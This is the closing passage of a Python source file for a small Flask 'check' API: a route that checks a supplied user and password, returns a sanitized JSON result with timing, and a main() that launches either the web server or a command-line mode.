            str(user), str(password), timeout=timeout, fetch_info=fetch_info
        )
        if save_result:
            _save_result(result)

        public_result = _sanitize_api_result(result)
        public_result["elapsed_ms"] = round(
            (time.perf_counter() - started_at) * 1000, 2
        )
        return jsonify({"ok": True, "result": public_result})

    return app


def api_main():
    app = create_app()
    host = os.environ.get("CHECK_API_HOST", "0.0.0.0")
    port = _env_int("CHECK_API_PORT", 5000, 1, 65535)
    app.run(host=host, port=port, threaded=True, use_reloader=False)


def main():
    if "--cli" in sys.argv[1:]:
        sys.argv.remove("--cli")
        cli_main()
        return
    api_main()

if __name__ == "__main__":
    main()
